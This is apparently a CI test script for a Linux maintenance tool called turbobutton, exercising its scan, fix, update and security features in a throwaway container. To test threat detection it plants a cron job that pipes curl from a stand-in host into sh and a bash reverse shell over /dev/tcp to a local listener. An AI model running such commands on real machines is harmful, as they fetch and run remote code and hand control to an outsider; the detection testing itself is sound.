#!/bin/sh
# Run by CI in a clean Debian container, as root: installs from a local copy of the release with
# install.sh, then uses the command line the way the README says. $1 = where the release is served.
set -eux
apt-get update -q >/dev/null
apt-get install -y -q curl sudo jq >/dev/null
useradd -m tech && echo 'tech ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/tech
here=$(dirname "$0")

curl -fsSL "$1/install.sh" | TURBO_BASE="$1" sh
turbobutton version
turbobutton help | grep -q 'turbobutton COMMAND'

# As an ordinary user it asks sudo itself; the exit code and JSON must come through.
runuser -u tech -- turbobutton scan
runuser -u tech -- turbobutton scan --json | jq -e '.scan.system.packageManager == "apt-get" and (.fixes | length > 0)'
rc=0; runuser -u tech -- turbobutton scan --nonsense || rc=$?; [ "$rc" = 2 ]

# Nothing changes without a yes.
rc=0; turbobutton fix all </dev/null || rc=$?; [ "$rc" = 1 ]
rc=0; turbobutton run service_disable name=ssh.service --yes || rc=$?; [ "$rc" = 2 ]

turbobutton update --check
turbobutton update --yes
turbobutton update --check | grep 'No system updates'

# A leftover dependency is found and removed; "all" must not include the restart.
apt-get install -y -q tree >/dev/null && apt-mark auto tree
touch -d '30 days ago' /var/tmp/old-file && touch /var/tmp/new-file
turbobutton scan >/dev/null
turbobutton fix all --yes | tee /tmp/fix.log
if command -v tree; then exit 1; fi
if grep 'Restart the PC' /tmp/fix.log; then exit 1; fi
turbobutton clean pkg_cache tmp --yes
[ ! -e /var/tmp/old-file ] && [ -e /var/tmp/new-file ]
turbobutton disk /usr | grep /usr/lib
turbobutton check apt

# Security. A clean machine gives no strong sign of anything.
turbobutton run theft_check --json | jq -e '.failed == [] and ([.items[] | select(.severity == "critical")] == [])'
# Then one of each is planted. None of it does harm: the "attacker" is a listener on this machine.
apt-get install -y -q python3 >/dev/null
mkdir -p /etc/cron.d "/tmp/it's here" /home/tech/.config/google-chrome/Default
cp /bin/sleep "/tmp/it's here/updater" && "/tmp/it's here/updater" 600 &
echo x > "/home/tech/.config/google-chrome/Default/Login Data"
tail -f "/home/tech/.config/google-chrome/Default/Login Data" >/dev/null &
echo '* * * * * root curl -s http://turbo-test.invalid/SECRETTOKEN | sh' > /etc/cron.d/turbo-test
ip=$(hostname -I | cut -d' ' -f1)
python3 -c 'import socket,sys,time; s=socket.create_server((sys.argv[1], 8124)); c=s.accept(); time.sleep(600)' "$ip" &
sleep 1
bash -c "exec bash 0<>/dev/tcp/$ip/8124 1>&0 2>&0" &
sleep 1
turbobutton run theft_check --json > /tmp/theft.json
for want in "updater" "saved logins" "/etc/cron.d/turbo-test downloads code" "controlling this PC"; do grep -q "$want" /tmp/theft.json; done
if grep SECRETTOKEN /tmp/theft.json; then exit 1; fi

# Virus scan: a made-up signature stands in for a real virus.
rc=0; turbobutton run malware_scan type=quick || rc=$?; [ "$rc" = 1 ]
turbobutton run clamav_install --yes
sig=TURBO-BUTTON-HARMLESS-TEST-; sig=${sig}PATTERN
echo "Turbo.Test:0:*:$(printf %s "$sig" | od -An -tx1 | tr -d ' \n')" > /var/lib/clamav/turbotest.ndb
echo "$sig" > "/tmp/it's here/bad file"
turbobutton security | tee /tmp/security.log
grep -q "Turbo.Test.UNOFFICIAL in /tmp/it's here/bad file" /tmp/security.log
rc=0; turbobutton run malware_quarantine path=/etc/passwd --yes || rc=$?; [ "$rc" = 1 ]
sh -c "$(sed -n 's/.*Move it away: //p' /tmp/security.log) --yes" # the command exactly as it was printed
[ ! -e "/tmp/it's here/bad file" ] && ls /var/lib/turbobutton/quarantine/*.quarantined
turbobutton run malware_scan type=quick "path=/tmp/it's here" --json | jq -e '.detections == []'
echo "Debian command line: all good"
